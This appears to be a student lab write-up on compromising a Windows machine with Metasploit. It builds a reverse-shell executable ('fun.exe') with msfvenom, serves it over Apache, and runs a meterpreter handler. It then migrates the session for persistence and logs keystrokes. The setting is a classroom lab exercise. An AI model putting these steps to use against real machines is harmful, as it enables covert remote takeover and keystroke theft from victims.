# Compromising-windows-using-Metasploit
Compromising windows using Metasploit
# Metasploit
Compromising windows using Metasploit

# AIM:

To Compromise windows using Metasploit .

## DESIGN STEPS:

### Step 1:

Install kali linux either in partition or virtual box or in live mode

### Step 2:

Investigate on the various categories of tools as follows:

### Step 3:

Open terminal and try execute some kali linux commands

## EXECUTION STEPS AND ITS OUTPUT:

Find the attackers ip address using ifconfig
## OUTPUT:
![01-ex06](img/01-ex06.png)

## STARTING METASPLOIT:

## OUTPUT
![02-ex06](img/02-ex06.png)

## CREATING MALICIOUS EXECUTABLE FILE

## OUTPUT
Create a malicious executable file fun.exe using msfvenom command
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.2 -f exe > fun.exe
## OUTPUT:
![03-ex06](img/03-ex06.png)

copy the fun.exe into the apache /var/www/html folder
## OUTPUT:
![04-ex06](img/04-ex06.png)

Start apache server
sudo systemctl apache2 start
## OUTPUT:
![05-ex06](img/05-ex06.png)

Check the status of apache2
## OUTPUT:
![06-ex06](img/06-ex06.png)


Invoke msfconsole:
## OUTPUT:

![02-ex06](img/02-ex06.png)


Type help or a question mark "?" to see the list of all available commands you can use inside msfconsole.
## OUTPUT:
![07-ex06](img/07-ex06.png)


Starting a command and control Server
use multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 0.0.0.0

## OUTPUT:
![09-ex06](img/09-ex06.png)



On the target Windows machine, open a Web browser and open this URL, replacing the IP address with the IP address of your Kali machine:
http://192.168.1.2/fun.exe  ( Replace IP address appropriately)
The file "fun.exe" downloads. 
## OUTPUT:
<img width="800" height="600" alt="apache" src="https://github.com/user-attachments/assets/57552dac-6152-4691-9914-76e3abd2bb25" />



Bypass any warning boxes, double-click the file, and allow it to run.
## OUTPUT:
<img width="800" height="600" alt="dialog" src="https://github.com/user-attachments/assets/0fb1dd66-4ddd-487d-97c2-f11f417aeb88" />



On kali/parrot give the command exploit
## OUTPUT:
![08-ex06](img/08-ex06.png)


To see a list of processes, at the meterpreter > prompt, execute this command:
ps  ⇒ can see the fun.exe process running with pid 1156
## OUTPUT:
![10-ex06](img/10-ex06.png)


The Metasploit shell is running inside the "fun.exe" process. If the user closes that process, or logs off, the connection will be lost.
To become more persistent, we'll migrate to a process that will last longer.
Let's migrate to the winlogon process.
At the meterpreter > prompt, execute this command:

migrate -N explorer.exe
## OUTPUT:
![11-ex06](img/11-ex06.png)

at meterpreter > prompt, execute this command:
netstat
A list of network connections appears, including one to a remote port of 4444, as highlighted in the image below.
Notice the "PID/Program name" value for this connection, which is redacted 
## OUTPUT:
![12-ex06](img/12-ex06.png)


Post Exploitation
The target is now owned. Following are meterpreter commands for key capturing in the target machine
keyscan_start	Begins capturing keys typed in the target. On the Windows target, open Notepad and type in some text, such as your name.
## OUTPUT:

![13-ex06](img/13-ex06.png)

<img width="800" height="600" alt="notepad" src="https://github.com/user-attachments/assets/cf348e2f-bfbb-4f6d-b7de-b858165a858b" />



keyscan_dump	Shows the keystrokes captured so far
## OUTPUT:
![14-ex06](img/14-ex06.png)

## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.



